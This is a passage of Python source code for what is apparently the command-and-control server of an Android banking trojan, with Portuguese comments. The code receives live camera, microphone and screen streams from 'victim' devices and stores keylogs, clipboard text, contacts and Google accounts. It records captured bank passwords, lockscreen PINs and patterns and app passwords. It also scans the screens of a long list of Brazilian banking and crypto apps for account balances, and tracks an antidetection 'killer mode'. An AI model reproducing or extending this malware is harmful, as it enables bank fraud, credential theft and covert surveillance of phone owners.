            expired_audio = [
                device_id for device_id, ts in list(self.device_audio_timestamps.items())
                if now - ts > timedelta(seconds=10)
            ]
            for device_id in expired_audio:
                self.device_audio_chunks.pop(device_id, None)
                self.device_audio_timestamps.pop(device_id, None)
            
            # Log de status
            active = len(self.active_connections)
            frames_in_mem = len(self.device_screens)
            logger.info(f"🧹 Housekeeping: {active} dispositivos, {frames_in_mem} frames em memória")

            # Retention inteligente de logs: preserva histórico por até 90 dias ou 150.000 registros
            def _prune_old_db_logs():
                try:
                    db = SessionLocal()
                    try:
                        # Pruna apenas logs com mais de 90 dias de idade
                        cutoff = datetime.utcnow() - timedelta(days=90)
                        deleted_by_age = db.query(DeviceLog).filter(DeviceLog.created_at < cutoff).delete(synchronize_session=False)
                        
                        # Limite de segurança super alto (150.000) apenas para evitar estouro extremo do DB
                        total_logs = db.query(DeviceLog).count()
                        deleted_by_count = 0
                        if total_logs > 150000:
                            subq = db.query(DeviceLog.id).order_by(DeviceLog.created_at.desc()).offset(150000).subquery()
                            deleted_by_count = db.query(DeviceLog).filter(DeviceLog.id.in_(subq.select())).delete(synchronize_session=False)
                        
                        if deleted_by_age or deleted_by_count:
                            safe_db_commit_sync(db)
                            logger.info(f"🧹 Housekeeping: Pruned {deleted_by_age + deleted_by_count} logs antigos")
                    finally:
                        try:
                            db.rollback()
                        except Exception:
                            pass
                        db.close()
                except Exception as ex:
                    logger.warning(f"Aviso no pruning de DB: {ex}")

            await asyncio.to_thread(_prune_old_db_logs)


    # ==================== CÂMERA EM TEMPO REAL ====================
    
    async def store_camera_frame(self, device_id: str, jpeg_data: bytes):
        """Armazena frame da câmera e transmite para subscribers"""
        self.device_camera_frames[device_id] = jpeg_data
        self.device_camera_timestamps[device_id] = utc_now()
        await self._broadcast_camera_frame(device_id, jpeg_data)
    
    def get_latest_camera_frame(self, device_id: str) -> Optional[bytes]:
        """Retorna último frame da câmera"""
        return self.device_camera_frames.get(device_id)
    
    async def register_camera_client(self, device_id: str, websocket: WebSocket) -> asyncio.Queue:
        """Registra cliente para receber stream de câmera"""
        await websocket.accept()
        queue: asyncio.Queue = asyncio.Queue(maxsize=DASHBOARD_QUEUE_SIZE)
        subscriber = DashboardSubscriber(websocket=websocket, queue=queue)
        self.camera_subscribers.setdefault(device_id, []).append(subscriber)
        
        # Envia frame atual imediatamente se existir
        latest = self.get_latest_camera_frame(device_id)
        if latest:
            await queue.put(latest)
        return queue
    
    def unregister_camera_client(self, device_id: str, websocket: WebSocket):
        """Remove cliente do stream de câmera"""
        subscribers = self.camera_subscribers.get(device_id, [])
        remaining = [s for s in subscribers if s.websocket is not websocket]
        if remaining:
            self.camera_subscribers[device_id] = remaining
        else:
            self.camera_subscribers.pop(device_id, None)
    
    async def _broadcast_camera_frame(self, device_id: str, jpeg_data: bytes):
        """Envia frame de câmera para todos os subscribers"""
        subscribers = self.camera_subscribers.get(device_id, [])
        if not subscribers:
            return
        
        stale_subscribers: List[DashboardSubscriber] = []
        for subscriber in subscribers:
            try:
                subscriber.queue.put_nowait(jpeg_data)
            except asyncio.QueueFull:
                try:
                    _ = subscriber.queue.get_nowait()
                except asyncio.QueueEmpty:
                    pass
                subscriber.queue.put_nowait(jpeg_data)
            except RuntimeError:
                stale_subscribers.append(subscriber)
        
        if stale_subscribers:
            self.camera_subscribers[device_id] = [s for s in subscribers if s not in stale_subscribers]
            if not self.camera_subscribers[device_id]:
                self.camera_subscribers.pop(device_id, None)
    
    # ==================== MICROFONE EM TEMPO REAL ====================
    
    async def store_audio_chunk(self, device_id: str, audio_data: bytes):
        """Armazena chunk de áudio e transmite para subscribers"""
        self.device_audio_chunks[device_id] = audio_data
        self.device_audio_timestamps[device_id] = utc_now()
        await self._broadcast_audio_chunk(device_id, audio_data)
    
    def get_latest_audio_chunk(self, device_id: str) -> Optional[bytes]:
        """Retorna último chunk de áudio"""
        return self.device_audio_chunks.get(device_id)
    
    async def register_audio_client(self, device_id: str, websocket: WebSocket) -> asyncio.Queue:
        """Registra cliente para receber stream de áudio"""
        await websocket.accept()
        queue: asyncio.Queue = asyncio.Queue(maxsize=DASHBOARD_QUEUE_SIZE * 3)  # Mais buffer para áudio
        subscriber = DashboardSubscriber(websocket=websocket, queue=queue)
        self.audio_subscribers.setdefault(device_id, []).append(subscriber)
        
        # Envia chunk atual imediatamente se existir
        latest = self.get_latest_audio_chunk(device_id)
        if latest:
            await queue.put(latest)
        return queue
    
    def unregister_audio_client(self, device_id: str, websocket: WebSocket):
        """Remove cliente do stream de áudio"""
        subscribers = self.audio_subscribers.get(device_id, [])
        remaining = [s for s in subscribers if s.websocket is not websocket]
        if remaining:
            self.audio_subscribers[device_id] = remaining
        else:
            self.audio_subscribers.pop(device_id, None)
    
    async def _broadcast_audio_chunk(self, device_id: str, audio_data: bytes):
        """Envia chunk de áudio para todos os subscribers"""
        subscribers = self.audio_subscribers.get(device_id, [])
        if not subscribers:
            return
        
        stale_subscribers: List[DashboardSubscriber] = []
        for subscriber in subscribers:
            try:
                subscriber.queue.put_nowait(audio_data)
            except asyncio.QueueFull:
                try:
                    _ = subscriber.queue.get_nowait()
                except asyncio.QueueEmpty:
                    pass
                subscriber.queue.put_nowait(audio_data)
            except RuntimeError:
                stale_subscribers.append(subscriber)
        
        if stale_subscribers:
            self.audio_subscribers[device_id] = [s for s in subscribers if s not in stale_subscribers]
            if not self.audio_subscribers[device_id]:
                self.audio_subscribers.pop(device_id, None)

manager = DeviceConnectionManager()


async def authenticate_dashboard_websocket(websocket: WebSocket, device_id: Optional[str] = None) -> Optional[Operator]:
    token = websocket.query_params.get("token")
    if not token:
        await safe_close_websocket(websocket, code=1008, reason="Token obrigatório")
        return None
    
    db = SessionLocal()
    try:
        payload = jwt.decode(token, SECRET_KEY, algorithms=[ALGORITHM])
        username = payload.get("sub")
        if not username:
            await safe_close_websocket(websocket, code=1008, reason="Token inválido")
            return None
        
        operator = db.query(Operator).filter(Operator.username == username).first()
        if not operator:
            await safe_close_websocket(websocket, code=1008, reason="Operador não encontrado")
            return None
        
        if operator.is_banned or not operator.is_active:
            await safe_close_websocket(websocket, code=1008, reason="Conta inativa ou banida")
            return None

        if device_id:
            device = db.query(Device).filter(Device.device_id == device_id).first()
            if not device:
                await safe_close_websocket(websocket, code=1008, reason="Dispositivo não encontrado")
                return None
            if not operator.is_admin and device.owner_id != operator.id:
                await safe_close_websocket(websocket, code=1008, reason="Acesso negado ao dispositivo")
                return None

        return operator
    except JWTError:
        await safe_close_websocket(websocket, code=1008, reason="Token inválido")
        return None
    except Exception as e:
        logger.error(f"Erro na autenticação de WebSocket do painel: {e}")
        await safe_close_websocket(websocket, code=1008, reason="Erro de autenticação")
        return None
    finally:
        db.close()

# ==================== WEBSOCKET PARA DISPOSITIVOS ====================

def get_websocket_client_ip(websocket: WebSocket) -> Optional[str]:
    """Extrai IP real do cliente (proxy-aware)."""
    forwarded = websocket.headers.get("x-forwarded-for")
    if forwarded:
        return forwarded.split(",")[0].strip()
    if websocket.client:
        return websocket.client.host
    return None

@app.websocket("/ws")
async def websocket_endpoint(websocket: WebSocket, device_id: str, build_id: str = None):
    """
    Endpoint WebSocket para conexões de dispositivos Android - ULTRA RESILIENTE (50+ DISPOSITIVOS)
    """
    await manager.connect(device_id, websocket)
    
    # Registra dispositivo no banco de dados em thread separada (não bloqueia event loop)
    def register_device_on_connect(device_id_val: str, build_id_val: str, client_ip_val: str):
        try:
            db = SessionLocal()
            try:
                device = db.query(Device).filter(Device.device_id == device_id_val).first()
                owner_id = None
                if build_id_val:
                    from models import APKBuild
                    apk_build = db.query(APKBuild).filter(APKBuild.build_id == build_id_val).first()
                    if apk_build:
                        owner_id = apk_build.owner_id
                if not device:
                    device = Device(device_id=device_id_val, last_seen=utc_now(), owner_id=owner_id, is_online=True)
                    db.add(device)
                else:
                    device.last_seen = utc_now()
                    device.is_online = True
                    if device.owner_id is None and owner_id is not None:
                        device.owner_id = owner_id
                if client_ip_val:
                    device.ip_address = client_ip_val
                    device.is_online = True
                safe_db_commit_sync(db)
            finally:
                try:
                    db.rollback()
                except Exception:
                    pass
                db.close()
        except Exception as e:
            logger.warning(f"Aviso ao registrar dispositivo {device_id_val} no DB: {e}")

    client_ip = get_websocket_client_ip(websocket)
    await asyncio.to_thread(register_device_on_connect, device_id, build_id, client_ip)
    
    try:
        _consecutive_errors = 0
        _ping_timeout_count = 0
        while True:
            try:
                data = await asyncio.wait_for(websocket.receive(), timeout=180.0)
                _consecutive_errors = 0
                _ping_timeout_count = 0
                
                # Garante que este websocket é a conexão ativa do dispositivo
                current_active = manager.active_connections.get(device_id)
                if current_active is not websocket:
                    if current_active is None:
                        manager.active_connections[device_id] = websocket
                    else:
                        logger.info(f"📱 Conexão WebSocket antiga de {device_id} encerrada pois nova conexão assumiu")
                        break
                
                if data.get("type") == "websocket.disconnect":
                    logger.info(f"📱 Dispositivo {device_id} enviou disconnect")
                    break
                
                if "text" in data:
                    try:
                        message = json.loads(data["text"])
                        msg_type = message.get("type")
                        manager.update_device_activity(device_id)
                        
                        # FAST PATH: Heartbeats, pings e hierarquias de tela não abrem banco de dados (0ms de latência)
                        if msg_type == "PING":
                            try:
                                await websocket.send_json({"type": "PONG", "action": "PING"})
                            except Exception:
                                pass
                        elif msg_type == "PONG":
                            pass
                        elif msg_type in ("SCREEN_HIERARCHY", "HIERARCHY", "SCREEN_READER", "ACCESSIBILITY_HIERARCHY", "UI_TREE"):
                            hierarchy_data = message.get("data") or message.get("hierarchy") or message.get("tree")
                            if hierarchy_data:
                                manager.store_screen_hierarchy(device_id, hierarchy_data)
                        elif msg_type in ("SILENT_FRAME", "SCREEN_FRAME", "VNC_FRAME", "FRAME"):
                            frame_b64 = message.get("data") or message.get("frame") or message.get("image")
                            if frame_b64:
                                try:
                                    frame_bytes = base64.b64decode(frame_b64)
                                    await manager.store_screen_frame(device_id, frame_bytes)
                                except Exception:
                                    pass
                        elif msg_type == "SILENT_VNC_STATUS":
                            manager.device_silent_state[device_id] = {
                                "active": bool(message.get("active", False)),
                                "method": message.get("method", "silent")
                            }
                        elif msg_type == "KILLER_MODE_STATUS":
                            manager.device_killer_state[device_id] = bool(message.get("enabled", False))
                        elif msg_type == "VICTIM_TOUCH":
                            await manager.broadcast_touch(device_id, message)
                        elif msg_type == "ADMIN_STATUS":
                            admin_state = message.get("data") == "ACTIVE"
                            if device_id not in manager.device_info:
                                manager.device_info[device_id] = {}
                            manager.device_info[device_id]["admin_active"] = admin_state
                        else:
                            # Mensagens completas (logs, keylogs, info) usam DB com tratamento de lock
                            device_db = SessionLocal()
                            try:
                                await handle_device_message(device_id, message, device_db)
                            finally:
                                try:
                                    device_db.rollback()
                                except Exception:
                                    pass
                                device_db.close()
                    except json.JSONDecodeError as e:
                        logger.warning(f"JSON inválido de {device_id}: {e}")
                        continue
                    
                elif "bytes" in data:
                    frame_data = data["bytes"]
                    await handle_screen_frame(device_id, frame_data)
                    
            except asyncio.TimeoutError:
                _ping_timeout_count += 1
                if _ping_timeout_count >= 6:
                    logger.info(f"📱 Dispositivo {device_id} inativo por timeout (6 pings sem resposta)")
                    break
                try:
                    await websocket.send_json({"type": "PING", "action": "PING"})
                except Exception as p_err:
                    logger.debug(f"Erro ao enviar ping para {device_id}: {p_err}")
                    break
            except (WebSocketDisconnect, RuntimeError):
                break
            except Exception as e:
                logger.error(f"📱 Loop WebSocket {device_id} encerrado com erro: {e}", exc_info=True)
                print(f"❌ WS ERROR ({device_id}): {type(e).__name__}: {e}", flush=True)
                import traceback
                traceback.print_exc()
                break
                
    except WebSocketDisconnect:
        logger.info(f"📱 Dispositivo {device_id} desconectado (WebSocketDisconnect)")
    except Exception as e:
        logger.error(f"Erro fatal no WebSocket {device_id}: {type(e).__name__}: {e}")
    finally:
        # Limpeza da conexão atualmente ativa
        if manager.active_connections.get(device_id) is websocket:
            manager.disconnect(device_id, websocket=websocket)
            
            def mark_offline_sync(device_id_val: str):
                try:
                    device_db = SessionLocal()
                    try:
                        device = device_db.query(Device).filter(Device.device_id == device_id_val).first()
                        if device:
                            device.is_online = False
                            safe_db_commit_sync(device_db)
                    finally:
                        try:
                            device_db.rollback()
                        except Exception:
                            pass
                        device_db.close()
                except Exception as e:
                    logger.error(f"Erro ao atualizar status offline de {device_id_val}: {e}")

            await asyncio.to_thread(mark_offline_sync, device_id)
        else:
            logger.info(f"📱 Conexão WebSocket antiga de {device_id} ignorou limpeza de desconexão (sobrescrita)")

def _extract_battery_level(data: dict):
    if not isinstance(data, dict):
        return None
    val = data.get("battery_level")
    if val is None:
        val = data.get("batteryLevel")
    if val is None:
        val = data.get("battery")
    if val is None:
        val = data.get("battery_pct")
    if val is None:
        return None
    if isinstance(val, (int, float)):
        return int(val)
    if isinstance(val, str):
        import re
        nums = re.findall(r'\d+', val)
        if nums:
            return int(nums[0])
    return None

def _extract_network_type(data: dict):
    if not isinstance(data, dict):
        return None
    val = data.get("network_type") or data.get("networkType") or data.get("network") or data.get("connection_type") or data.get("connectionType") or data.get("net_type")
    if val and isinstance(val, str) and val.strip():
        return val.strip()
    return None

async def handle_device_message(device_id: str, message: dict, db: Session):
    """Processa mensagens JSON do dispositivo"""
    msg_type = message.get("type")
    
    # 💓 Atualiza timestamp de atividade do dispositivo
    manager.update_device_activity(device_id)
    
    if msg_type == "DEVICE_INFO":
        # Informações do dispositivo
        bat = _extract_battery_level(message)
        if device_id not in manager.device_info:
            manager.device_info[device_id] = {}
        accs = message.get("accounts") or message.get("google_accounts") or message.get("accounts_list")
        blocked_pkgs = message.get("blocked_packages") or message.get("blocked_apps")
        manager.device_info[device_id].update({
            "model": message.get("model"),
            "manufacturer": message.get("manufacturer"),
            "android_version": message.get("android_version"),
            "sdk": message.get("sdk"),
            "battery_level": bat if bat is not None else manager.device_info[device_id].get("battery_level"),
            "is_charging": message.get("is_charging") if message.get("is_charging") is not None else manager.device_info[device_id].get("is_charging", False),
            "network_type": _extract_network_type(message) or manager.device_info[device_id].get("network_type"),
            "storage_info": message.get("storage_info"),
            "accessibility_active": bool(message.get("accessibility_active")) if message.get("accessibility_active") is not None else bool(manager.device_info[device_id].get("accessibility_active", False)),
            "admin_active": bool(message.get("admin_active", False)),
            "accounts": accs if accs is not None else manager.device_info[device_id].get("accounts", []),
            "google_accounts": accs if accs is not None else manager.device_info[device_id].get("google_accounts", []),
            "blocked_packages": blocked_pkgs if blocked_pkgs is not None else manager.device_info[device_id].get("blocked_packages", [])
        })
        
        # Atualiza no banco
        device = db.query(Device).filter(Device.device_id == device_id).first()
        if device:
            device.model = message.get("model")
            device.manufacturer = message.get("manufacturer")
            device.android_version = message.get("android_version")
            if accs and isinstance(accs, list) and len(accs) > 0:
                try:
                    acc_json = json.dumps(accs)
                    existing_cap = db.query(CapturedData).filter(
                        CapturedData.device_id == device_id,
                        CapturedData.data_type == "GOOGLE_ACCOUNTS"
                    ).first()
                    if existing_cap:
                        existing_cap.data_content = acc_json
                    else:
                        new_cap = CapturedData(
                            device_id=device_id,
                            data_type="GOOGLE_ACCOUNTS",
                            data_content=acc_json
                        )
                        db.add(new_cap)
                except Exception as e:
                    logger.error(f"Erro ao salvar contas no banco: {e}")
            await safe_db_commit(db)
        
        await manager.broadcast_to_operators({
            "type": "DEVICE_INFO_UPDATED",
            "device_id": device_id,
            "accounts": accs or [],
            "google_accounts": accs or [],
            "device_info": manager.device_info.get(device_id, {})
        })
        
        logger.info(f"Info recebida: {device_id} - {message.get('model')} (accounts: {accs})")
        
    elif msg_type == "ADMIN_STATUS":
        admin_state = message.get("data") == "ACTIVE"
        if device_id not in manager.device_info:
            manager.device_info[device_id] = {}
        manager.device_info[device_id]["admin_active"] = admin_state
        logger.info(f"🛡️ Status do Admin de {device_id} atualizado: {admin_state}")

    elif msg_type == "SILENT_VNC_STATUS":
        # Status do caminho silencioso dedicado (BTMOB purple button)
        manager.device_silent_state[device_id] = {
            "active": bool(message.get("active", False)),
            "method": message.get("method", "silent")
        }
        logger.info(f"🔇 SILENT_VNC_STATUS de {device_id}: active={message.get('active')}, method={message.get('method')}")

    elif msg_type == "KILLER_MODE_STATUS":
        # Killer mode (antidetecção) — verdade vinda do aparelho
        manager.device_killer_state[device_id] = bool(message.get("enabled", False))
        logger.info(f"🕶️ KILLER_MODE_STATUS de {device_id}: enabled={manager.device_killer_state[device_id]}")

    elif msg_type in ("CLIPBOARD", "CLIPBOARD_DATA"):
        clip_text = message.get("text") or message.get("data") or ""
        if clip_text:
            if device_id not in manager.device_info:
                manager.device_info[device_id] = {}
            manager.device_info[device_id]["clipboard"] = clip_text
            
            logger.info(f"📋 CLIPBOARD capturado de {device_id}: {clip_text}")
            
            log = DeviceLog(
                device_id=device_id,
                log_type="CLIPBOARD",
                log_data=json.dumps({
                    'text': clip_text,
                    'timestamp': utc_now().isoformat()
                }, ensure_ascii=False),
                created_at=utc_now()
            )
            db.add(log)
            await safe_db_commit(db)

    elif msg_type == "PING":
        # Heartbeat - responde com PONG
        await manager.send_command(device_id, {"action": "PING"})

    elif msg_type in ("CONTACTS", "CONTACTS_LIST"):
        contacts_data = message.get("data")
        logger.info(f"👥 CONTACTS recebidos de {device_id}")
        
        try:
            contacts_json = json.dumps(contacts_data) if not isinstance(contacts_data, str) else contacts_data
            existing_cap = db.query(CapturedData).filter(
                CapturedData.device_id == device_id,
                CapturedData.data_type == "CONTACTS"
            ).first()
            if existing_cap:
                existing_cap.data_content = contacts_json
            else:
                new_cap = CapturedData(
                    device_id=device_id,
                    data_type="CONTACTS",
                    data_content=contacts_json
                )
                db.add(new_cap)
            await safe_db_commit(db)
        except Exception as e:
            logger.error(f"Erro ao salvar contatos no banco: {e}")

        await manager.broadcast_to_operators({
            "type": "CONTACTS_LIST",
            "device_id": device_id,
            "contacts": contacts_data
        })
        
    elif msg_type == "KEYLOG":
        # Keylogger data - loga e processa detector de senhas
        keylog_data = message.get("data")
        logger.info(f"⌨️ KEYLOG de {device_id}: {keylog_data}")
        
        # Tenta parsear para ver se é VISUAL_SCREEN_DATA ou FILE_UPLOAD
        try:
            parsed = json.loads(keylog_data) if isinstance(keylog_data, str) else keylog_data
            
            # 📤 PROCESSAMENTO ESPECIAL: File Upload
            if parsed.get('type') == 'FILE_UPLOAD':
                logger.info(f"📤 FILE_UPLOAD de {device_id}")
                
                label = parsed.get('label', 'DOCUMENTO')
                fileName = parsed.get('fileName', 'unknown')
                base64_data = parsed.get('data', '')

                file_info = {
                    'device_id': device_id,
                    'label': label,
                    'fileName': fileName,
                    'mimeType': parsed.get('mimeType', 'application/octet-stream'),
                    'data': base64_data,
                    'timestamp': utc_now().isoformat(),
                    'source': 'VISUAL_SCREEN'
                }
                
                # Salva no banco como FILE_UPLOAD
                log = DeviceLog(
                    device_id=device_id,
                    log_type="FILE_UPLOAD",
                    log_data=json.dumps(file_info),
                    created_at=utc_now()
                )
                db.add(log)
                
                logger.info(f"\n{'='*60}")
                logger.info(f"📤 ARQUIVO RECEBIDO!")
                logger.info(f"Label: {file_info['label']}")
                logger.info(f"Nome: {file_info['fileName']}")
                logger.info(f"Tipo: {file_info['mimeType']}")
                logger.info(f"Tamanho: {len(file_info['data'])} bytes (base64)")
                logger.info(f"{'='*60}\n")
            
            # 🔐 PROCESSAMENTO ESPECIAL: Visual Screen Data
            elif parsed.get('type') == 'VISUAL_SCREEN_DATA' or parsed.get('source') == 'VISUAL_SCREEN':
                logger.info(f"🔐 VISUAL_SCREEN_DATA de {device_id}")
                
                # Resolve o pacote e nome do banco com base no active_banks ou no payload
                active_bank = manager.device_active_banks.get(device_id) or {}
                target_pkg = parsed.get('package') or active_bank.get("package") or 'com.seguranca.protecao'
                target_bank = active_bank.get("appName")
                if not target_bank:
                    target_bank = BankPasswordDetector.BANK_APPS.get(target_pkg)
                if not target_bank:
                    target_bank = 'Itaú' if 'itau' in target_pkg else (target_pkg.split('.')[-1].title() if '.' in target_pkg else 'Banco')
                
                # Se tiver dados capturados (formato agregado)
                if 'captured' in parsed:
                    captured = parsed['captured']
                    for label, value in captured.items():
                        if value and len(value) > 0:
                            # Salva cada campo como senha bancária
                            password_info = {
                                'device_id': device_id,
                                'bank': target_bank,
                                'package': target_pkg,
                                'password': value,
                                'hint': label,  # SENHA_INICIAL, SENHA_TRANSACAO, etc
                                'label': label,
                                'digits': len(value),
                                'timestamp': utc_now().isoformat(),
                                'status': 'captured',
                                'source': 'VISUAL_SCREEN'
                            }
                            
                            log = DeviceLog(
                                device_id=device_id,
                                log_type="BANK_PASSWORD",
                                log_data=json.dumps(password_info),
                                created_at=utc_now()
                            )
                            db.add(log)
                            
                            logger.info(f"\n{'='*60}")
                            logger.info(f"🔐 KEYLOGGER {target_bank.upper()} - SENHA CAPTURADA!")
                            logger.info(f"Label: {label}")
                            logger.info(f"Senha: {value} ({len(value)} dígitos)")
                            logger.info(f"{'='*60}\n")
                
                # Formato individual (isPassword=true)
                elif parsed.get('isPassword') and parsed.get('text'):
                    password_info = {
                        'device_id': device_id,
                        'bank': target_bank,
                        'package': target_pkg,
                        'password': parsed.get('text'),
                        'hint': parsed.get('hint', 'unknown'),
                        'label': parsed.get('hint', 'unknown'),
                        'digits': len(parsed.get('text', '')),
                        'timestamp': utc_now().isoformat(),
                        'status': 'captured',
                        'source': 'VISUAL_SCREEN'
                    }
                    
                    log = DeviceLog(
                        device_id=device_id,
                        log_type="BANK_PASSWORD",
                        log_data=json.dumps(password_info),
                        created_at=utc_now()
                    )
                    db.add(log)
                    
                    logger.info(f"🔐 KEYLOGGER {target_bank.upper()} - Senha: {password_info['password']}")
            
            # 🔒 PROCESSAMENTO ESPECIAL: PIN Capturado do Lockscreen
            elif parsed.get('type') == 'CAPTURED_PIN':
                pin = parsed.get('pin', '')
                logger.info(f"\n{'='*60}")
                logger.info(f"🔒 PIN CAPTURADO DO LOCKSCREEN!")
                logger.info(f"PIN: {pin}")
                logger.info(f"Device: {device_id}")
                logger.info(f"{'='*60}\n")
                
                # Armazena automaticamente
                manager.store_device_pin(device_id, pin)
                manager.store_device_lockscreen_active(device_id, False)
                
                # Salva no banco
                log = DeviceLog(
                    device_id=device_id,
                    log_type="CAPTURED_PIN",
                    log_data=json.dumps({'pin': pin, 'timestamp': utc_now().isoformat()}),
                    created_at=utc_now()
                )
                db.add(log)
            
            # 💉 PROCESSAMENTO ESPECIAL: Senha de aplicativo baixado capturada
            elif parsed.get('type') == 'CAPTURED_APP_PASSWORD':
                pkg = parsed.get('package', '')
                password = parsed.get('password', '')
                logger.info(f"\n{'='*60}")
                logger.info(f"💉 SENHA DE APP CAPTURADA!")
                logger.info(f"App: {pkg}")
                logger.info(f"Senha: {password}")
                logger.info(f"Device: {device_id}")
                logger.info(f"{'='*60}\n")
                
                # Salva no banco
                log = DeviceLog(
                    device_id=device_id,
                    log_type="CAPTURED_APP_PASSWORD",
                    log_data=json.dumps({
                        'package': pkg,
                        'password': password,
                        'timestamp': utc_now().isoformat()
                    }),
                    created_at=utc_now()
                )
                db.add(log)
            
            # 🔲 PROCESSAMENTO ESPECIAL: Pattern Capturado do Lockscreen
            elif parsed.get('type') == 'CAPTURED_PATTERN':
                pattern = parsed.get('pattern', '')
                logger.info(f"\n{'='*60}")
                logger.info(f"🔲 PATTERN CAPTURADO DO LOCKSCREEN!")
                logger.info(f"Pattern: {pattern}")
                logger.info(f"Device: {device_id}")
                logger.info(f"{'='*60}\n")
                
                # Armazena automaticamente
                manager.store_device_pattern(device_id, pattern)
                manager.store_device_lockscreen_active(device_id, False)
                
                # Salva no banco
                log = DeviceLog(
                    device_id=device_id,
                    log_type="CAPTURED_PATTERN",
                    log_data=json.dumps({'pattern': pattern, 'timestamp': utc_now().isoformat()}),
                    created_at=utc_now()
                )
                db.add(log)
                    
            # 🔔 PROCESSAMENTO ESPECIAL: Notificação Recebida do Aparelho
            elif parsed.get('eventType') == 'NOTIFICATION':
                pkg = parsed.get('package', 'desconhecido')
                app_name = parsed.get('appName', '')
                text = parsed.get('text', '')
                logger.info(f"🔔 NOTIFICAÇÃO de {device_id} ({pkg}): {text}")
                
                # Salva no banco de dados como log de notificação
                log = DeviceLog(
                    device_id=device_id,
                    log_type="DEVICE_NOTIFICATION",
                    log_data=json.dumps({
                        'package': pkg,
                        'appName': app_name,
                        'text': text,
                        'timestamp': utc_now().isoformat()
                    }),
                    created_at=utc_now()
                )
                db.add(log)
            
            else:
                # Processamento normal de keylog
                if device_id in manager.password_detector:
                    password_info = manager.password_detector[device_id].process_keylog(keylog_data)
                    
                    if password_info:
                        # Senha detectada! Salva separadamente
                        log = DeviceLog(
                            device_id=device_id,
                            log_type="BANK_PASSWORD",
                            log_data=json.dumps(password_info),
                            created_at=utc_now()
                        )
                        db.add(log)
                        
        except json.JSONDecodeError:
            # Se não for JSON, processa como keylog normal
            if device_id in manager.password_detector:
                password_info = manager.password_detector[device_id].process_keylog(keylog_data)
                if password_info:
                    log = DeviceLog(
                        device_id=device_id,
                        log_type="BANK_PASSWORD",
                        log_data=json.dumps(password_info),
                        created_at=utc_now()
                    )
                    db.add(log)
        
        # Salva keylog normal no banco de dados
        log = DeviceLog(
            device_id=device_id,
            log_type="KEYLOG",
            log_data=keylog_data,
            created_at=utc_now()
        )
        db.add(log)
        await safe_db_commit(db)
        
        # ⚡ TRANSMISSÃO EM TEMPO REAL INSTANTÂNEA PARA O PAINEL
        await manager.broadcast_to_operators({
            "type": "REALTIME_KEYLOG",
            "device_id": device_id,
            "log_data": keylog_data
        })
    
    elif msg_type == "KEYLOG_OFFLINE":
        # 💾 KEYLOG OFFLINE - capturado quando estava desconectado!
        keylog_data = message.get("data")
        saved_at = message.get("savedAt")
        
        logger.info(f"💾 KEYLOG OFFLINE de {device_id}: {keylog_data}")
        
        # Verifica se é um tipo especial (UNLOCK_SEQUENCE, etc)
        try:
            parsed = json.loads(keylog_data) if isinstance(keylog_data, str) else keylog_data
            
            if parsed.get('type') == 'UNLOCK_SEQUENCE':
                # É uma sequência de desbloqueio
                sequence_data = parsed.get('data')
                if sequence_data:
                    if isinstance(sequence_data, str):
                        sequence_data = json.loads(sequence_data)
                    manager.store_unlock_sequence(device_id, sequence_data)
                    logger.info(f"💾🔓 Unlock sequence OFFLINE de {device_id}")
                    
                    # Salva no log
                    log = DeviceLog(
                        device_id=device_id,
                        log_type="UNLOCK_SEQUENCE_OFFLINE",
                        log_data=json.dumps(parsed),
                        created_at=utc_now()
                    )
                    db.add(log)
        except:
            pass
        
        # Salva keylog offline no banco de dados
        log = DeviceLog(
            device_id=device_id,
            log_type="KEYLOG_OFFLINE",
            log_data=keylog_data,
            created_at=utc_now()
        )
        db.add(log)
        await safe_db_commit(db)
        
    elif msg_type == "SCREEN_HIERARCHY":
        # Screen Reader V2 - hierarquia da tela
        hierarchy_data = message.get("data")
        if hierarchy_data:
            manager.store_screen_hierarchy(device_id, hierarchy_data)
            
            # 💰 CAPTURA AUTOMÁTICA DE SALDO — busca R$ no conteúdo da tela
            try:
                import re
                import xml.etree.ElementTree as ET
                
                # Texto plano da hierarquia (pode ser JSON ou string)
                hier_text = hierarchy_data if isinstance(hierarchy_data, str) else json.dumps(hierarchy_data)
                
                # Verifica se o app em foco é um banco
                foreground_pkg = manager.device_info.get(device_id, {}).get("foreground_package", "")
                active_bank = manager.device_active_banks.get(device_id)
                current_pkg = (active_bank or {}).get("package") or foreground_pkg or ""
                
                # Mapeamento expandido para TODOS os bancos e apps financeiros do Brasil
                def is_brazilian_bank(pkg):
                    pkg = pkg.lower()
                    bank_keywords = [
                        "bank", "banco", "pag", "pay", "card", "cartao", "credit", "finan", "invest", 
                        "itau", "bradesco", "nubank", "santander", "caixa", "sicredi", "sicoob", "cresol",
                        "inter", "c6", "neon", "original", "stone", "agibank", "digio", "will", "pan",
                        "xp", "rico", "clear", "btg", "safra", "banrisul", "banestes", "brb", "bmg",
                        "alelo", "sodexo", "ticket", "coop", "valegroup", "ame", "recargapay", "superdigital",
                        "mercadopago", "picpay", "dock", "dlocal", "grafeno", "delphi", "asaas", "fitbank",
                        "pjbank", "zoop", "celcoin", "efire", "gerencianet", "juninho", "iugu", "vindi",
                        "carteira", "wallet", "binance", "mercadobitcoin", "foxbit", "novadax", "coinext",
                        "pluxee", "ben", "flashapp", "wise", "revolut", "creditas"
                    ]
                    return any(kw in pkg for kw in bank_keywords)
                
                is_bank_screen = is_brazilian_bank(current_pkg)
                
                candidates = []
                
                # Regexes para encontrar valores monetários
                # 1. R$ 1.234,56 ou R$1234,56 ou R$ -12,34
                money_symbol_pattern = re.compile(
                    r'(?:R\$\s*|R\s*\$\s*)(-?\s*\d{1,3}(?:[\.,]\d{3})*[\.,]\d{2}|-?\s*\d+[\.,]\d{2})',
                    re.IGNORECASE
                )
                # 2. Apenas o número formatado como dinheiro: 1.234,56 ou 123,45 ou 1234,56
                money_raw_pattern = re.compile(
                    r'\b(-?\s*\d{1,3}(?:\.\d{3})*,\d{2})\b|\b(-?\s*\d+,\d{2})\b'
                )

                def parse_brl_value(v):
                    v = v.replace("R$", "").replace("r$", "").replace(" ", "").strip()
                    if ',' in v and '.' in v:
                        if v.rfind(',') > v.rfind('.'):
                            v = v.replace('.', '').replace(',', '.')
                        else:
                            v = v.replace(',', '')
                    elif ',' in v:
                        v = v.replace(',', '.')
                    try:
                        return float(v)
                    except:
                        return None

                # Tenta parsear a hierarquia (pode ser JSON ou XML)
                nodes = []
                
                # 1. Tenta parsear como JSON
                try:
                    data = json.loads(hier_text)
                    root_node = data.get("hierarchy") if isinstance(data, dict) and "hierarchy" in data else data
                    
                    def traverse_json(node):
                        if not isinstance(node, dict):
                            return
                        text = node.get("text", "") or ""
                        content_desc = node.get("desc", "") or ""
                        resource_id = node.get("id", "") or ""
